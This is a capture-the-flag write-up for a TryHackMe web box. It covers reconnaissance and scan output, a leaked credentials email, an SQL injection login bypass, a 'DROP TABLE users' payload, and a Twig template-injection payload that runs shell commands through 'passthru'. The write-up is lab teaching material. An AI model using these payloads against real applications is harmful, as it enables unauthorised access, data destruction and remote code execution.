# Injectis — TryHackMe Writeup

A walkthrough of **Injectis**, a medium-difficulty web pentesting challenge on TryHackMe. The box chains client-side input validation bypass, a disclosed internal email revealing default credentials, SQL injection filter bypass to authenticate as a privileged account, and Server-Side Template Injection (SSTI) against a vulnerable version of Twig to achieve remote command execution and flag retrieval.

---

## Table of Contents

- [Machine Information](#machine-information)
- [Reconnaissance](#reconnaissance)
  - [Full Port Scan](#full-port-scan)
  - [Service and Version Detection](#service-and-version-detection)
- [Enumeration](#enumeration)
  - [Directory and File Fuzzing](#directory-and-file-fuzzing)
  - [Client-Side Validation Bypass](#client-side-validation-bypass)
  - [Identifying a Vulnerable Twig Version](#identifying-a-vulnerable-twig-version)
  - [Disclosed Internal Email](#disclosed-internal-email)
- [Initial Foothold](#initial-foothold)
  - [SQL Injection Filter Bypass](#sql-injection-filter-bypass)
  - [Escalating to Superadmin](#escalating-to-superadmin)
- [Exploitation](#exploitation)
  - [Server-Side Template Injection](#server-side-template-injection)
  - [Achieving Command Execution](#achieving-command-execution)
  - [Flag Retrieval](#flag-retrieval)
- [Summary](#summary)

---

## Machine Information

| Property | Value |
|---|---|
| Platform | TryHackMe |
| Difficulty | Medium |
| Category | Web Pentesting |
| OS | Linux |
| Target IP | `10.48.136.22` |

---

## Reconnaissance

### Full Port Scan

An initial all-port Nmap scan was run against the target to identify open services.

```text
Nmap scan report for ip-10-48-136-22.ap-south-1.compute.internal (10.48.136.22)
Host is up, received reset ttl 64 (0.00030s latency).
Scanned at 2026-08-30 03:37:52 UTC for 2s
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
```

### Service and Version Detection

A follow-up scan with service and version detection was run to fingerprint each open port.

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Injectics Leaderboard
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Key findings:

- **SSH** — `OpenSSH 8.2p1` on Ubuntu, not pursued further.
- **HTTP** — Apache 2.4.41 serving a PHP application titled "Injectics Leaderboard", with the `PHPSESSID` cookie missing the `httponly` flag.

---

## Enumeration

### Directory and File Fuzzing

Directory and file brute-forcing was performed against the web root using `gobuster`.

```text
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/login.php            (Status: 200) [Size: 5401]
/index.php            (Status: 200) [Size: 6588]
/logout.php           (Status: 302) [Size: 0] [--> index.php]
/.htaccess            (Status: 403) [Size: 277]
/styles.css           (Status: 200) [Size: 1432]
/functions.php        (Status: 200) [Size: 0]
/dashboard.php        (Status: 302) [Size: 0] [--> dashboard.php]
/script.js            (Status: 200) [Size: 1088]
/conn.php             (Status: 200) [Size: 0]
/banner.jpg           (Status: 200) [Size: 433129]
```

A further round of directory enumeration surfaced additional top-level paths:

```text
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/js                   (Status: 301) [Size: 309] [--> http://10.48.136.22/js/]
/css                  (Status: 301) [Size: 310] [--> http://10.48.136.22/css/]
/javascript           (Status: 301) [Size: 317] [--> http://10.48.136.22/javascript/]
/phpmyadmin           (Status: 301) [Size: 317] [--> http://10.48.136.22/phpmyadmin/]
/flags                (Status: 301) [Size: 312] [--> http://10.48.136.22/flags/]
/vendor               (Status: 301) [Size: 313] [--> http://10.48.136.22/vendor/]
/server-status        (Status: 403) [Size: 277]
```

### Client-Side Validation Bypass

The discovered `script.js` file revealed the application's client-side input validation logic, which blocked a fixed set of SQL-related keywords on the login form.

```javascript
const invalidKeywords = ['or', 'and', 'union', 'select', '"', "'"];
for (let keyword of invalidKeywords) {
    if (username.includes(keyword)) {
        alert('Invalid keywords detected');
        return false;
    }
}
```

This filtering was found to be enforced only client-side: while the standard login page blocked these keywords, the admin login path did not apply the same restriction, raising the possibility of an unfiltered backend SQL injection point.

### Identifying a Vulnerable Twig Version

Further enumeration, aided by `dirsearch`, located a `composer.json` file under the `vendor` directory, disclosing the application's dependencies:

```json
{
  "require": {
    "twig/twig": "2.14.0"
  }
}
```

This version of Twig was identified as vulnerable, indicating a potential Server-Side Template Injection (SSTI) vector further along the application's input handling.

### Disclosed Internal Email

An internal email, accessible through the application, was found describing a maintenance service ("Injectics") configured to automatically reinsert default credentials into the `users` table if it were ever deleted or corrupted, running once per minute.

```text
From: dev@injectics.thm
To: superadmin@injectics.thm
Subject: Update before holidays

Hey,

Before heading off on holidays, I wanted to update you on the latest changes to the website. I have implemented several enhancements and enabled a special service called Injectics. This service continuously monitors the database to ensure it remains in a stable state.

To add an extra layer of safety, I have configured the service to automatically insert default credentials into the `users` table if it is ever deleted or becomes corrupted. This ensures that we always have a way to access the system and perform necessary maintenance. I have scheduled the service to run every minute.

Here are the default credentials that will be added:

| Email                     | Password                |
|---------------------------|--------------------------|
| superadmin@injectics.thm  | superSecurePasswd101    |
| dev@injectics.thm         | devPasswd123            |

Please let me know if there are any further updates or changes needed.

Best regards,
Dev Team
```

This disclosed two sets of credentials tied to privileged accounts, to be combined with the SQL injection vector identified earlier.

---

## Initial Foothold

### SQL Injection Filter Bypass

With the client-side keyword filter confirmed to be bypassable via the admin login path, an authentication-bypass SQL injection payload was submitted directly against the backend:

```
username=a%27||1=1-- &password=superSecurePasswd101&function=login
```

This payload successfully authenticated as the `dev` account, reaching the application's dashboard.

### Escalating to Superadmin

From the dashboard, several application functions were tested for further SQL injection opportunities. A destructive payload was tried across these inputs:

```sql
; DROP TABLE users; /* --
```

Given the maintenance service described in the disclosed email, deleting the `users` table caused the default credentials — including those for `superadmin@injectics.thm` — to be automatically reinserted shortly afterward. After waiting for this scheduled reinsertion, authentication as `superadmin@injectics.thm` succeeded, granting access to higher-privileged dashboard functionality and an additional flag.

---

## Exploitation

### Server-Side Template Injection

With superadmin access established, the dashboard's "first name" field was tested for Server-Side Template Injection, consistent with the vulnerable Twig version identified earlier.

```
{{7*7}}
```

The application evaluated this expression and returned `49`, confirming that user-supplied input in this field was being rendered as a Twig template rather than treated as plain text.

### Achieving Command Execution

With SSTI confirmed, a Twig payload was crafted to achieve arbitrary command execution using Twig's `sort` and `passthru` filters:

```
{{['ls -lha','']|sort('passthru')|join}}
```

This returned the output of the injected `ls -lha` command directly in the application's response, confirming full command execution on the server.

### Flag Retrieval

The same technique was used to locate and read the flag file directly:

```
Welcome, ./flags/5d8af1dc14503c7e4bdc8e51a3469f48.txt find -type f -name "*.txt" 2>/dev/null!
```

Reading the disclosed flag file path completed the challenge.

---

## Summary

| Stage | Technique |
|---|---|
| Recon | Nmap full port scan and service/version detection |
| Enumeration | Directory/file fuzzing, client-side validation review, dependency disclosure via `composer.json` |
| Foothold | SQL injection filter bypass on the admin login path using leaked default credentials |
| Privilege Escalation | `DROP TABLE` abuse of an automated credential-reinsertion service to regain superadmin access |
| Exploitation | SSTI against a vulnerable Twig version, leveraged for remote command execution |

**Attack chain overview:**

1. Directory and file fuzzing uncovered the application's client-side validation script and a vulnerable Twig dependency declared in `composer.json`.
2. An internal email disclosed default credentials automatically reinserted into the database by a maintenance service running every minute.
3. The admin login path was found not to enforce the client-side keyword filter, allowing an SQL injection authentication bypass combined with the leaked `dev` credentials.
4. A destructive `DROP TABLE users` payload triggered the maintenance service's automatic credential reinsertion, after which the `superadmin` account's leaked password became valid again.
5. With superadmin access, a dashboard input field was confirmed vulnerable to Server-Side Template Injection against the known-vulnerable Twig version.
6. A Twig SSTI payload using `sort('passthru')` was used to achieve arbitrary command execution on the server.
7. The flag file was located and read directly through the SSTI-based command execution, completing the challenge.

---

# Jai Shri Ram
